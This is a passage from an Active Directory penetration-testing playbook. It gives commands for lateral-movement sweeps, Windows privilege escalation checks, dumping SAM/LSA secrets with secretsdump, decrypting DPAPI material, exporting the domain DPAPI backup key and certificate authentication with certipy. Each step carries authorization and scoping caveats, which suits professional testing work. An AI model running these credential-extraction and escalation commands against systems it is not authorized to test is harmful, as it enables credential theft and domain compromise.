* [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) for any newly usable identity
* [AD-LAT-01](active-directory-penetration-testing-playbook.md#ad-lat-01) for authorized service/host access

**Alternative branch**

* Continue current-domain coverage

#### 19.1 Cross-domain escalation rules <a href="#id-19-1-cross-domain-escalation-rules" id="id-19-1-cross-domain-escalation-rules"></a>

* The forest, not an individual domain within it, is the AD security boundary. Treat full control of a writable child-domain DC as a forest-level risk. Validate the concrete escalation mechanism rather than assuming every historical ExtraSIDs command will work. Cross-forest trusts are a separate boundary with different filtering rules.
* Golden-ticket ExtraSIDs/SIDHistory-style escalation is a high-impact proof and should be attempted only when explicitly approved.
* External/forest trusts may expose resources without granting directory control. Enumerate actual ACLs and local rights across the trust.
* Selective authentication can prevent logon even when a trust exists; “Allowed to Authenticate” becomes a relevant ACL.
* When forest control is already demonstrated through a safer path, do not execute additional ticket-forging paths solely for completeness.

### 20. Host access and lateral movement <a href="#id-20-host-access-and-lateral-movement" id="id-20-host-access-and-lateral-movement"></a>

#### AD-LAT-01 — Determine remote management paths <a href="#ad-lat-01-determine-remote-management-paths" id="ad-lat-01-determine-remote-management-paths"></a>

**Status:** `CURRENT`

**Entry state:** S3–S6\
**Result type:** `ACCESS`\
**Risk of execution:** `LOW`

**Goal**

Identify where the current credential has interactive or administrative access over SMB, WinRM, WMI, RDP or MSSQL without immediately executing commands.

**Prerequisites**

Previously validated credential and a scoped target list derived from identity-to-host relationships. Authentication sweeps can create failed-logon events and lockout risk.

**Commands**

_SMB privilege sweep_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;CIDR>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>'
</code></pre></td></tr></tbody></table>

_WinRM privilege sweep_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc winrm '&#x3C;CIDR>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>'
</code></pre></td></tr></tbody></table>

_RDP auth check_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc rdp '&#x3C;CIDR>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>'
</code></pre></td></tr></tbody></table>

**Interpretation**

Record each host/protocol and administrative status. Prefer the least invasive management protocol if a shell is required.

**If unsuccessful**

Credential may still have application/database/share rights even with no remote shell.

**Finding logic**

Lateral-movement ability is usually the consequence of excessive privilege/credential reuse, not a standalone protocol finding.

**Next**

* [AD-HOST-01](active-directory-penetration-testing-playbook.md#ad-host-01) — local privilege and secret sources
* Update BloodHound owned hosts

**Alternative branch**

* Return to directory-level paths

#### AD-LAT-02 — Pass-the-Hash / Kerberos ticket reuse <a href="#ad-lat-02-pass-the-hash-kerberos-ticket-reuse" id="ad-lat-02-pass-the-hash-kerberos-ticket-reuse"></a>

Use the single canonical validation procedure in [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01), selecting the NT-hash or Kerberos-cache variant. Chapter 24 maps each credential type to its restrictions. This branch does not require repeating authentication sweeps already recorded for the same identity, host and protocol.

After success, record only newly demonstrated host/service access and continue with [AD-HOST-01](active-directory-penetration-testing-playbook.md#ad-host-01). After failure, check credential type, ticket lifetime/SPN, NTLM restrictions and target authorization before attempting another protocol.

### 21. Local privilege escalation on Windows <a href="#id-21-local-privilege-escalation-on-windows" id="id-21-local-privilege-escalation-on-windows"></a>

#### AD-HOST-01 — Local privilege and configuration audit <a href="#ad-host-01-local-privilege-and-configuration-audit" id="ad-host-01-local-privilege-and-configuration-audit"></a>

**Status:** `CURRENT`

**Entry state:** S5\
**Result type:** `CANDIDATE`\
**Risk of execution:** `LOW`

**Goal**

On an authorized shell, inventory token privileges, services, scheduled tasks, writable paths, UAC/AppLocker/WDAC policy and local administrators before using exploit code.

**Prerequisites**

A Windows shell in the identity being assessed, a reviewed local PrivescCheck copy and a record of elevation state.

**Commands**

_Identity/token_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>whoami /all
</code></pre></td></tr></tbody></table>

_Local groups_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
2
</code></pre></td><td><pre><code>whoami /groups
Get-LocalGroupMember -SID 'S-1-5-32-544'
</code></pre></td></tr></tbody></table>

_Privilege audit_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>powershell.exe -NoProfile -ExecutionPolicy Bypass -Command ". .\PrivescCheck.ps1; Invoke-PrivescCheck"
</code></pre></td></tr></tbody></table>

For application-control policy, continue with [AD-HOST-03](active-directory-penetration-testing-playbook.md#ad-host-03) after recording the current token.

Run the privilege audit in the user context whose boundary is being assessed. PrivescCheck deliberately skips or gates checks when elevated to avoid misleading ACL results. `ExecutionPolicy Bypass` affects that process policy; it is not a bypass of WDAC, AppLocker or every enforced policy.

**Interpretation**

A concrete local misconfiguration/privilege becomes a candidate. Validate it manually before exploitation.

**If unsuccessful**

No obvious local privilege path; search credential material and domain privileges rather than spraying local exploits.

**Finding logic**

Report the underlying service/file/registry/privilege misconfiguration, not merely the output of an automated PEAS-style tool.

**Next**

* [AD-HOST-02](active-directory-penetration-testing-playbook.md#ad-host-02) — SeImpersonate if present
* Service/task/path-specific proof
* [AD-CRED-01](active-directory-penetration-testing-playbook.md#ad-cred-01) — credentials if admin is achieved

**Alternative branch**

* [AD-SHARE-01](active-directory-penetration-testing-playbook.md#ad-share-01)/[AD-ACL-01](active-directory-penetration-testing-playbook.md#ad-acl-01) from domain context

#### AD-HOST-02 — SeImpersonate / SeAssignPrimaryToken privilege <a href="#ad-host-02-seimpersonate-seassignprimarytoken-privilege" id="ad-host-02-seimpersonate-seassignprimarytoken-privilege"></a>

**Status:** `CURRENT`

**Entry state:** S5\
**Result type:** `ACCESS`\
**Risk of execution:** `HIGH`

**Goal**

Determine whether a service account token privilege can be converted to SYSTEM through an appropriate local impersonation primitive.

**Prerequisites**

A service/token context holding the relevant privilege and an OS-compatible local authentication/impersonation primitive. A present but disabled privilege may still be enableable by the process.

**Commands**

_Confirm privilege_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>whoami /priv
</code></pre></td></tr></tbody></table>

**Interpretation**

Possession of a relevant token privilege is a prerequisite, not proof of SYSTEM access. A disabled privilege is not necessarily absent: a process may be able to enable a privilege already present in its token. Select a technique compatible with OS patch level and service context; prove SYSTEM with a benign command.

**If unsuccessful**

Do not run potato-family exploits without the prerequisite privilege/path.

**Finding logic**

Excessive service-account local privilege can be reportable; severity depends on the initial access boundary and host value.

**Next**

* Use one scope-approved contemporary technique such as PrintSpoofer/GodPotato only after validating compatibility
* After SYSTEM: [AD-CRED-01](active-directory-penetration-testing-playbook.md#ad-cred-01) if credential access is authorized

**Alternative branch**

* Check service DACLs, scheduled tasks, writable binaries, installer policies and credentials

**Operational notes**

* Potato-family exploit compatibility changes with Windows builds and mitigations; installed tool documentation and OS validation are mandatory.

#### AD-HOST-03 — UAC, AppLocker and WDAC boundary assessment <a href="#ad-host-03-uac-applocker-and-wdac-boundary-assessment" id="ad-host-03-uac-applocker-and-wdac-boundary-assessment"></a>

**Status:** `CURRENT`

**Entry state:** S5\
**Result type:** `CANDIDATE`\
**Risk of execution:** `LOW` for policy inventory / `HIGH` for bypass validation

**Goal**

Determine whether UAC token boundaries and application-control policy materially restrict the current compromised context before selecting any local bypass technique. Avoid generic “UAC bypass” or “AppLocker bypass” testing without first proving the relevant policy/token condition.

**Prerequisites**

A Windows shell and access to the effective application-control/token policy for the tested context.

**Commands**

Reuse the token inventory from [AD-HOST-01](active-directory-penetration-testing-playbook.md#ad-host-01); recollect only if the process identity or elevation state changed.

_UAC policy_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
</code></pre></td></tr></tbody></table>

_Effective AppLocker policy_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-AppLockerPolicy -Effective | Format-List
</code></pre></td></tr></tbody></table>

_Device Guard / WDAC-related state_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard | Format-List *
</code></pre></td></tr></tbody></table>

**Interpretation**

Separate the questions:

* Is the current identity already a local administrator but running with a filtered/non-elevated token?
* Is UAC enabled and what elevation boundary applies to this session?
* Is AppLocker/WDAC actually enforced for the executable/script type and user context being tested?
* Does an allowed execution path cross the intended security boundary?

A policy gap is a candidate until an unauthorized execution/elevation outcome is demonstrated.

**If unsuccessful**

No useful policy/token gap was identified. Do not cycle through public bypasses merely for completeness; continue service/task/path and credential/domain paths.

**Additional evidence**

* user SID/group membership
* token integrity/elevation state
* UAC configuration
* effective AppLocker rules
* WDAC/Device Guard state
* exact allowed/blocked execution test if one is performed

**Finding logic**

UAC is not a security boundary equivalent to separate credentials, and membership in local Administrators is not itself a UAC vulnerability. Report an application-control or privilege-boundary weakness only when policy intent is clear and the tested context can cross it in a security-relevant way.

**Next**

* Use one build/policy-compatible proof that demonstrates the minimum required execution/elevation impact.
* If SYSTEM/admin is reached: [AD-CRED-01](active-directory-penetration-testing-playbook.md#ad-cred-01) only when credential access is approved.

### 22. Credential extraction and sensitive Windows material <a href="#id-22-credential-extraction-and-sensitive-windows-material" id="id-22-credential-extraction-and-sensitive-windows-material"></a>

#### AD-CRED-01 — SAM / LSA / cached credentials <a href="#ad-cred-01-sam-lsa-cached-credentials" id="ad-cred-01-sam-lsa-cached-credentials"></a>

**Status:** `CURRENT`

**Entry state:** S8\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `HIGH`

**Goal**

When administrative access is explicitly in scope, determine whether local registry secrets reveal local password hashes, service secrets or cached domain logons.

**Prerequisites**

Administrative access to the selected member host and required remote registry/SMB access, or already acquired matching SAM/SECURITY/SYSTEM hives.

**Commands**

_Remote Impacket_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-secretsdump '&#x3C;domain>/&#x3C;user>:&#x3C;password>@&#x3C;target>'
</code></pre></td></tr></tbody></table>

_Offline hives_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-secretsdump -sam SAM -security SECURITY -system SYSTEM LOCAL
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter              | Meaning                                                  |
| ---------------------- | -------------------------------------------------------- |
| secretsdump            | Impacket example for SAM/LSA/NTDS extraction and DCSync. |
| -sam/-security/-system | Offline registry hive inputs.                            |
| LOCAL                  | Offline/local parsing target keyword.                    |

**Interpretation**

Classify each artifact: local NT hash, LSA secret, cached domain credential, machine-account secret. Do not assume every output line is reusable over the network.

**If unsuccessful**

Protection, permissions, credential isolation or missing hives prevented extraction.

**Finding logic**

Credential material accessible from a compromised low-tier host becomes important when it crosses tiers or is reused elsewhere.

**Next**

* [AD-LAT-02](active-directory-penetration-testing-playbook.md#ad-lat-02) for reusable hashes
* [AD-DPAPI-01](active-directory-penetration-testing-playbook.md#ad-dpapi-01) for DPAPI-linked secrets
* Re-run BloodHound for newly compromised identities

**Alternative branch**

* [AD-DPAPI-01](active-directory-penetration-testing-playbook.md#ad-dpapi-01)
* Ticket/certificate stores

**Reference**

* [https://github.com/fortra/impacket](https://github.com/fortra/impacket)

#### AD-CRED-02 — LSASS credential material <a href="#ad-cred-02-lsass-credential-material" id="ad-cred-02-lsass-credential-material"></a>

**Status:** `CURRENT`

**Entry state:** S8\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `HIGH`

**Goal**

If explicitly permitted, determine whether an administrative compromise exposes reusable logon secrets/tickets in LSASS despite Credential Guard and modern protections.

**Prerequisites**

Administrative host access, recorded Credential Guard/PPL state and a selected collection method compatible with the build and engagement limits.

**Commands**

Reuse the Device Guard query from [AD-HOST-03](active-directory-penetration-testing-playbook.md#ad-host-03) and preserve the protection state before selecting a collection method.

Check `SecurityServicesRunning` for Credential Guard and investigate LSASS PPL separately. Device Guard status alone does not prove that LSASS dumping is blocked. If no collection attempt was made, record `PREREQUISITES_REVIEWED`, not `TESTED_NO_FINDING`.

**Interpretation**

Any recovered cleartext/hash/ticket must be tied to a logon session, user, source host and privilege. Stop after obtaining sufficient proof; do not dump every endpoint.

**If unsuccessful**

An actual collection failure needs attribution: Credential Guard, PPL, EDR, permissions, tool incompatibility and absence of useful sessions are different outcomes. Only an observed and explained protection result supports a positive control conclusion.

**Finding logic**

The report should focus on why a lower-trust compromise exposed higher-trust credentials, not on “Mimikatz worked”.

**Next**

* Validate only the highest-value newly exposed identity
* Update attack graph

**Alternative branch**

* DPAPI, service secrets, tickets and application credential stores

**Operational notes**

* This playbook intentionally does not prescribe a single LSASS-dumping binary because tool/EDR interaction changes quickly and may be disruptive.

#### AD-CRED-03 — Search accessible host data for configuration secrets <a href="#ad-cred-03-search-accessible-host-data-for-configuration-secrets" id="ad-cred-03-search-accessible-host-data-for-configuration-secrets"></a>

**Status:** `CURRENT`

**Entry state:** S5\
**Result type:** `CANDIDATE`\
**Risk of execution:** `LOW` when scoped and read-only

**Goal**

Search locations already accessible to the current user for credentials, tokens, connection strings and deployment secrets before moving to memory dumping. File/configuration exposure is often safer to prove and easier to remediate than invasive credential extraction.

**Prerequisites**

Access to the selected user/application locations; inventory readable paths before content collection.

**High-value locations**

* user profile documents/scripts/history
* PowerShell history
* unattended/setup files
* application/web configuration files
* scheduled-task scripts
* deployment/automation scripts
* mapped shares and locally cached configuration
* browser/application credential stores, with DPAPI handling delegated to [AD-DPAPI-01](active-directory-penetration-testing-playbook.md#ad-dpapi-01)

**Commands**

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ChildItem "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine" -Force -ErrorAction SilentlyContinue
</code></pre></td></tr></tbody></table>

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ScheduledTask | Select-Object TaskName,TaskPath,State,@{N='User';E={$_.Principal.UserId}},@{N='RunLevel';E={$_.Principal.RunLevel}}
</code></pre></td></tr></tbody></table>

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-CimInstance Win32_Service | Select-Object Name,StartName,PathName,State
</code></pre></td></tr></tbody></table>

For content searching, restrict patterns and directories to the engagement scope; avoid recursive whole-disk searches on production servers without need.

**Interpretation**

Classify each secret by type and owner, then validate it through [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) rather than blindly reusing it. A path or username alone is information; a readable reusable secret is credential exposure.

**If unsuccessful**

No obvious accessible file/config secret found. Continue DPAPI or other explicitly approved credential paths only when justified.

**Additional evidence**

* file/config path
* owner/ACL
* secret type, redacted in ordinary notes
* identity/service associated with it
* validation result

**Finding logic**

Readable reusable credentials/tokens by an unintended principal are normally reportable. Severity depends on reachable privilege and reuse.

**Next**

* [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01)
* [AD-DPAPI-01](active-directory-penetration-testing-playbook.md#ad-dpapi-01) if the secret is DPAPI-protected

### 23. DPAPI <a href="#id-23-dpapi" id="id-23-dpapi"></a>

#### AD-DPAPI-01 — DPAPI master keys and application secrets <a href="#ad-dpapi-01-dpapi-master-keys-and-application-secrets" id="ad-dpapi-01-dpapi-master-keys-and-application-secrets"></a>

**Status:** `CURRENT`

**Entry state:** S5–S8 or scoped offline evidence

**Result type:** `CREDENTIAL`

**Risk of execution:** `HIGH` for live secret collection; offline parsing does not modify the source host

**Goal**

Determine whether an already accessible protected secret can be decrypted, preserving the link between blob, master key, owner and decryption prerequisite.

**Prerequisites**

A selected blob, its matching master-key file and an applicable decryption route. Identify user versus machine/SYSTEM context before choosing keys. A domain user backup key is not a substitute for machine DPAPI material; newer application-specific protection can add further conditions.

**Procedure**

1. Record the application, owner SID, source paths and master-key GUID. Work on a copy of the selected evidence.
2. Select the existing decryption prerequisite: user password/hash where applicable, recovered master key, domain backup key for backed-up user master keys, or machine-context material.
3. Decrypt the matching master key, then only the selected artifact type. Do not run all-user triage merely to answer a one-credential question.
4. Record recovered material in the protected inventory and return to [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) if authentication validation is relevant.

**Commands — offline examples**

Decrypt a domain-user master-key file using an already obtained domain backup key:

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-dpapi masterkey -file '&#x3C;masterkey_file>' -pvk '&#x3C;domain_backup_key.pvk>'
</code></pre></td></tr></tbody></table>

Decrypt a Credential Manager file with its recovered master key:

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-dpapi credential -file '&#x3C;credential_file>' -key '&#x3C;decrypted_masterkey_hex>'
</code></pre></td></tr></tbody></table>

`masterkey` and `credential` are different input formats. The `-key` value above is recovered key material, not the account NT hash or the `.pvk` filename. Preserve any application-specific entropy requirement when parsing generic DPAPI blobs.

**Live collection alternative**

NetExec exposes `--dpapi` in `nxc smb --help`; it is not established by searching the module list with `-L`. Its collection scope may include multiple profiles and secrets. dploot has separate user, machine and artifact-specific subcommands. Choose one that matches the agreed evidence scope and the installed version; a help command alone is not a completed DPAPI assessment.

**Interpretation and evidence**

Successful decryption proves exposure of the selected secret under the documented key/access conditions. Failure can mean mismatched files, missing keys/entropy or additional protection, not a general absence of recoverable secrets. Record source owner/path, GUID, key provenance, artifact type and a redacted result. DPAPI itself is not a vulnerability; report the access or tier-separation failure that made the secret available.

**Next**

[AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) for usable credentials; [AD-CERT-01](active-directory-penetration-testing-playbook.md#ad-cert-01) for certificates/private keys; [AD-DPAPI-02](active-directory-penetration-testing-playbook.md#ad-dpapi-02) only if domain backup-key acquisition is separately required.

**References**

* [Impacket DPAPI implementation, 0.13.1](https://github.com/fortra/impacket/blob/impacket_0_13_1/examples/dpapi.py)
* [dploot](https://github.com/zblurx/dploot)
* [Microsoft: domain DPAPI backup keys](https://learn.microsoft.com/en-us/windows/win32/seccng/cng-dpapi-backup-keys-on-ad-domain-controllers)

#### AD-DPAPI-02 — Domain DPAPI backup key <a href="#ad-dpapi-02-domain-dpapi-backup-key" id="ad-dpapi-02-domain-dpapi-backup-key"></a>

**Status:** `CURRENT`

**Entry state:** S9\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `HIGH`

**Goal**

When Tier-0/domain-level access is already proven and extraction is explicitly approved, determine whether the domain DPAPI backup key can be obtained as impact evidence. This key can recover backed-up DPAPI master keys for domain users, with broad retrospective exposure implications. It is not a universal machine/SYSTEM DPAPI decryption key; machine-context recovery uses separate material such as DPAPI\_SYSTEM.

**Prerequisites**

Domain Administrator-equivalent backup-key retrieval rights, a selected DC and a protected destination for the exported key.

**Commands**

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>dploot backupkey -d '&#x3C;domain>' -u '&#x3C;admin>' -p '&#x3C;password>' -t '&#x3C;dc_fqdn_or_ip>'
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                                                                                         |
| --------- | --------------------------------------------------------------------------------------------------------------- |
| backupkey | Retrieve domain DPAPI backup keys from a Domain Controller.                                                     |
| -d        | Domain.                                                                                                         |
| -u / -p   | Authorized authentication identity. Prefer a safer secret-input method when supported by the installed release. |
| -t        | Target Domain Controller.                                                                                       |

**Interpretation**

The exported domain backup key (commonly written as `key.pvk`) is Tier-0 credential material. Possession materially broadens the ability to decrypt DPAPI-protected data for domain users when the corresponding backed-up master keys and protected blobs are available. Do not bulk-decrypt client data merely because the key was obtained.

**If unsuccessful**

The current identity/path could not retrieve the backup key. Do not weaken controls or repeat invasive retrieval attempts once domain impact is otherwise established.

**Additional evidence**

* domain/DC
* identity used and privilege basis
* protected evidence reference for the exported key
* tool/version
* one minimal authorized decryption proof if required

**Finding logic**

Obtaining the backup key with legitimate Domain Admin-equivalent rights is usually **impact evidence of Tier-0 compromise**, not a separate vulnerability. The underlying finding is the path that provided those rights. If a lower-trust identity can retrieve it, that permission failure is independently critical.

**Next**

* Stop broad collection.
* If required, validate one scoped DPAPI artifact with [AD-DPAPI-01](active-directory-penetration-testing-playbook.md#ad-dpapi-01).
* Treat dependent exposed secrets as rotation candidates during remediation.

**Alternative branch**

* Continue only the credential paths needed to prove the already identified finding.

**Reference**

* [https://github.com/zblurx/dploot](https://github.com/zblurx/dploot)

### 24. Credential-type routing <a href="#id-24-credential-type-routing" id="id-24-credential-type-routing"></a>

| Material                                    | Validate or transform                                                                                                   | Limits / next branch                                                                                                               |
| ------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------- |
| Cleartext password                          | [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01)                                               | Correct domain/local identity; one successful protocol does not establish every logon right.                                       |
| NT hash                                     | [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) hash variant                                  | NTLM where accepted; Kerberos RC4 key use is separate and requires RC4 support. Never substitute a NetNTLM response or DCC2 value. |
| AES128/AES256 long-term key                 | Request a TGT with the example below                                                                                    | Correct principal, realm, KDC, encryption type and time.                                                                           |
| TGT / service ticket / ccache / kirbi       | Inspect validity and principal; [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) cache variant | A service ticket is scoped to a service; a TGT and TGS are not interchangeable. Convert file format only when required.            |
| PFX / certificate plus private key          | [AD-CERT-01](active-directory-penetration-testing-playbook.md#ad-cert-01)                                               | Trust, EKU and identity mapping must support the selected PKINIT or Schannel path.                                                 |
| NetNTLMv1/v2 response                       | [AD-CRACK-01](active-directory-penetration-testing-playbook.md#ad-crack-01)                                             | Offline password verification. Relay needs a live compatible exchange, not an arbitrary stored capture.                            |
| AS-REP / TGS / MS-SNTP material             | [AD-CRACK-01](active-directory-penetration-testing-playbook.md#ad-crack-01)                                             | Match the exact format/encryption type and preserve account attribution.                                                           |
| DPAPI blob / master key / domain backup key | [AD-DPAPI-01](active-directory-penetration-testing-playbook.md#ad-dpapi-01)                                             | Owner/context, matching files, key provenance and any additional protection matter.                                                |

_AES-key-to-TGT conversion_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-getTGT -aesKey '&#x3C;aes_key>' '&#x3C;domain>/&#x3C;user>' -dc-ip '&#x3C;dc_ip>'
</code></pre></td></tr></tbody></table>

_Inspect an existing cache_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
2
</code></pre></td><td><pre><code>export KRB5CCNAME='/secure/path/user.ccache'
klist
</code></pre></td></tr></tbody></table>

_Convert a Kerberos credential container when needed_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-ticketConverter '&#x3C;ticket.kirbi>' '&#x3C;ticket.ccache>'
</code></pre></td></tr></tbody></table>

Conversion changes the container, not the ticket principal, privileges, service scope or validity. Preserve the original file and verify the converted cache before reuse.

#### AD-CERT-01 — Certificate credential handling: PKINIT, Schannel and identity mapping <a href="#ad-cert-01-certificate-credential-handling-pkinit-schannel-and-identity-mapping" id="ad-cert-01-certificate-credential-handling-pkinit-schannel-and-identity-mapping"></a>

**Status:** `CURRENT`

**Entry state:** S6\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `MEDIUM`

**Goal**

Given a PFX or certificate/private-key pair, determine which AD identity it maps to and whether it provides Kerberos PKINIT and/or LDAP Schannel authentication under the environment’s current certificate-mapping policy.

**Prerequisites**

Certificate and matching private key; an issuer trusted for the relevant authentication purpose and a compatible identity mapping.

**Commands**

_Inspect the public certificate without exporting the private key_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
2
</code></pre></td><td><pre><code>certipy cert -pfx 'identity.pfx' -nokey -out 'identity.crt'
openssl x509 -in 'identity.crt' -noout -text
</code></pre></td></tr></tbody></table>

_Attempt certificate authentication_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>certipy auth -pfx '&#x3C;identity.pfx>' -dc-ip '&#x3C;dc_ip>'
</code></pre></td></tr></tbody></table>

For the public certificate export, `-nokey` suppresses private-key output and `-out` chooses the file. `openssl x509 -noout -text` displays decoded certificate fields. A bare `certipy cert -pfx ...` may export the private key to stdout and is not the inspection recipe.

For a certificate compatible with LDAP Schannel mapping, the explicit alternative is:

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>certipy auth -pfx '&#x3C;identity.pfx>' -dc-ip '&#x3C;dc_ip>' -ldap-shell
</code></pre></td></tr></tbody></table>

An LDAP shell is authenticated access, not an authorization to modify arbitrary objects. PKINIT failure does not establish Schannel success; evaluate each mapping path independently.

**Parameters**

| Parameter | Meaning                                                                        |
| --------- | ------------------------------------------------------------------------------ |
| cert      | Local certificate/key import and export; use -nokey for the inspection recipe. |
| -pfx      | Input PKCS#12/PFX containing certificate and private key.                      |
| auth      | Authenticate using certificate material.                                       |
| -dc-ip    | Domain Controller address used for the authentication workflow.                |

**Interpretation**

Successful certificate authentication proves the certificate is a reusable credential for the mapped AD identity. If the workflow returns a TGT or NT-hash-equivalent material, inventory each artifact separately; they have different use and lifetime.

**If unsuccessful**

Failure may come from certificate expiration/revocation, missing authentication EKU/application policy, account mapping, strong certificate binding, absent PKINIT support, wrong CA trust, DNS/time or a mismatch between certificate and private key. It does not automatically invalidate the original AD CS misconfiguration.

**Additional evidence**

* PFX evidence reference, never inline secret in notes
* subject and SAN
* issuer and serial number
* template if known
* validity period
* EKU/application policies
* mapped principal
* authentication method and result

**Finding logic**

A certificate is credential material. The reportable weakness is normally how an unauthorized principal obtained an authentication-capable certificate/private key or why mapping allowed impersonation.

**Next**

* Store resulting TGT/ccache/hash as separate credential records.
* [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) — validate only necessary target access.
* Re-run BloodHound/ACL analysis as the certificate-backed principal.

**Alternative branch**

* Re-check the exact AD CS ESC/mapping prerequisites.
* Test Schannel/PKINIT only when the certificate characteristics support that path.
* Do not repeatedly request new certificates without understanding the failed mapping.

**Reference**

* [https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)

#### AD-CERT-02 — Discover certificates and private-key material on an accessed host <a href="#ad-cert-02-discover-certificates-and-private-key-material-on-an-accessed-host" id="ad-cert-02-discover-certificates-and-private-key-material-on-an-accessed-host"></a>

**Status:** `CURRENT`

**Entry state:** S5\
**Result type:** `CANDIDATE`\
**Risk of execution:** `LOW` for inventory / `HIGH` for private-key export

**Goal**

Identify authentication-capable certificates already present on a compromised/authorized host before requesting new certificates. Existing certificates can outlive passwords and may map to privileged users, computers or services.

**Prerequisites**

Access to the intended certificate store. Certificate visibility, key presence, key usability and key exportability are separate questions.

**Commands**

_Current-user certificate store_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ChildItem Cert:\CurrentUser\My | Select-Object Subject,Issuer,Thumbprint,NotBefore,NotAfter,HasPrivateKey,EnhancedKeyUsageList
</code></pre></td></tr></tbody></table>

_Local-machine certificate store — requires rights to read the relevant store_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ChildItem Cert:\LocalMachine\My | Select-Object Subject,Issuer,Thumbprint,NotBefore,NotAfter,HasPrivateKey,EnhancedKeyUsageList
</code></pre></td></tr></tbody></table>

_Native certificate-store view_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
